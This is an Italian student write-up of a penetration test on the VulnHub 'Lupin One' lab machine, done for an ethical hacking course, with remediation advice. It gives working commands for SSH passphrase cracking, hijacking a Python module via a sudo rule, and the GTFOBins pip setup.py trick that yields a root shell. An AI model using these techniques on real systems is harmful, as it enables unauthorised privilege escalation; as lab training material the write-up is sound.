# 🕵️ VulnHub Lupin One — Penetration Test Writeup

![Difficulty](https://img.shields.io/badge/Difficulty-Medium-yellow)
![Platform](https://img.shields.io/badge/Platform-VulnHub-blue)
![OS](https://img.shields.io/badge/OS-Debian-A81D33)
![Status](https://img.shields.io/badge/Root-Obtained-success)

Writeup del penetration test condotto sulla macchina vulnerabile **[Lupin One](https://www.vulnhub.com/entry/empire-lupinone,751/)** (VulnHub), realizzato interamente da remoto nell'ambito del corso **Cybersecurity & Ethical Hacking** di EPICODE.

> 📄 Il report completo in formato PDF è disponibile in questo repository: [`Report_di_Penetration_Test___Lupin_One.pdf`](./Report_di_Penetration_Test___Lupin_One.pdf)

## 👥 Team

**Seven Hacking Sins** — Corso Cybersecurity & Ethical Hacking, EPICODE
Docente: Paolo Rampino

## 🖥️ Informazioni sul Target

| Campo | Valore |
|---|---|
| IP | `192.168.56.104` |
| Hostname | LupinOne |
| OS | Debian GNU/Linux 5.10.0-8-amd64 |
| Porte aperte | `22/tcp` (SSH), `80/tcp` (HTTP) |

## 🔎 Catena di Attacco (Attack Chain)

```
ARP scan + Nmap → Enumerazione web (Gobuster + robots.txt)
    → Fuzzing ffuf (/~secret) → chiave SSH cifrata in Base58
    → Cracking passphrase (John the Ripper) → accesso SSH (icex64)
    → sudo su script Python modificabile → arsene
    → sudo su pip (GTFOBins) → root → flag
```

### 1. Ricognizione di Rete
Scansione ARP sulla rete locale per individuare l'host attivo: `192.168.56.104`.

### 2. Port & Service Scanning (Nmap)
```bash
nmap -sV 192.168.56.104
```
Risultato: `22/tcp` SSH (OpenSSH 8.4p1 Debian) e `80/tcp` HTTP (Apache 2.4.48).

### 3. Enumerazione Web
Con **Gobuster** individuate le directory `image/`, `javascript/`, `manual/` e il file `robots.txt`, che riporta `Disallow: /~myfiles`.

### 4. Fuzzing con ffuf
Fuzzing su `/~FUZZ` → individuata la directory `/~secret`, contenente un messaggio dell'utente **icex64** che dichiara di aver nascosto lì una chiave privata SSH protetta da passphrase forte. Un secondo fuzzing su `/~secret/FUZZ` rivela il file `mysecret.txt` con contenuto cifrato.

### 5. Decodifica e Recupero della Chiave SSH
Il contenuto di `mysecret.txt` è codificato in **Base58**: decodificato, restituisce la chiave privata `lupin_key` (protetta comunque da passphrase).

### 6. Cracking della Passphrase (John the Ripper)
```bash
/usr/share/john/ssh2john.py lupin_key > hash_lupin
john --wordlist=/usr/share/wordlists/fasttrack.txt hash_lupin
```
Passphrase recuperata: **`P@55w0rd!`**

### 7. Accesso SSH Iniziale
```bash
ssh -i lupin_key icex64@192.168.56.104
```
Accesso come utente `icex64`, recuperata la flag parziale `user.txt`.

### 8. Privilege Escalation: icex64 → arsene
`sudo -l` rivela:
```
(arsene) NOPASSWD: /usr/bin/python3.9 /home/arsene/heist.py
```
Lo script importa il modulo standard `webbrowser`. Modificando `/usr/lib/python3.9/webbrowser.py` con `os.system("/bin/bash")`, l'esecuzione sudo dello script genera una shell come **arsene**.

### 9. Privilege Escalation: arsene → root
`sudo -l` rivela:
```
(root) NOPASSWD: /usr/bin/pip
```
Sfruttando la tecnica nota da **GTFOBins**:
```bash
TF=$(mktemp -d)
echo "import os; os.execl('/bin/sh', 'sh', '-c', 'sh <$(tty) >$(tty) 2>$(tty)')" > $TF/setup.py
sudo pip install $TF
```
L'installazione del pacchetto malevolo esegue `setup.py` con privilegi root → shell **root** interattiva.

### 10. Flag Finale
```bash
cat /root/root.txt
```
`3mp!r3{congratulations_you_manage_to_pwn_the_lupin1_box}`

## 🐞 Vulnerabilità Riscontrate

| # | Vulnerabilità | Descrizione |
|---|---|---|
| 1 | Information Disclosure | `robots.txt` e directory nascoste (`/~secret`) espongono contenuti sensibili non protetti |
| 2 | Credenziali deboli | Passphrase della chiave SSH crackabile con wordlist comune (fasttrack) |
| 3 | Misconfigurazione sudo (script modificabile) | Esecuzione sudo di uno script Python scrivibile → code injection via import di moduli |
| 4 | Misconfigurazione sudo (pip) | Esecuzione di `pip` con privilegi root via sudo → RCE durante l'installazione di pacchetti (tecnica GTFOBins) |

## 🛠️ Strumenti Utilizzati

- `nmap` — scansione porte e servizi
- `gobuster` / `ffuf` — enumerazione e fuzzing directory web
- Decoder Base58 (online) — recupero chiave privata SSH
- `ssh2john.py` + `John the Ripper` — cracking passphrase chiave SSH
- `sudo -l` — enumerazione privilegi
- GTFOBins (`pip`) — privilege escalation finale a root

## 📌 Raccomandazioni

1. Non esporre file o directory sensibili tramite `robots.txt` o percorsi "nascosti" prevedibili.
2. Proteggere le chiavi private SSH con passphrase robuste, non presenti in wordlist comuni.
3. Evitare di concedere permessi sudo su script scrivibili dall'utente o che importano moduli non sandboxati.
4. Non assegnare privilegi sudo a binari come `pip`, `python`, `tar`, ecc. che consentono l'esecuzione arbitraria di codice (verificare sempre su GTFOBins prima di configurare regole sudo).

## ⚠️ Disclaimer

Attività condotta esclusivamente a scopo didattico su una macchina vulnerabile scaricata da VulnHub, in un ambiente di laboratorio isolato. Non utilizzare queste tecniche su sistemi reali senza autorizzazione esplicita.
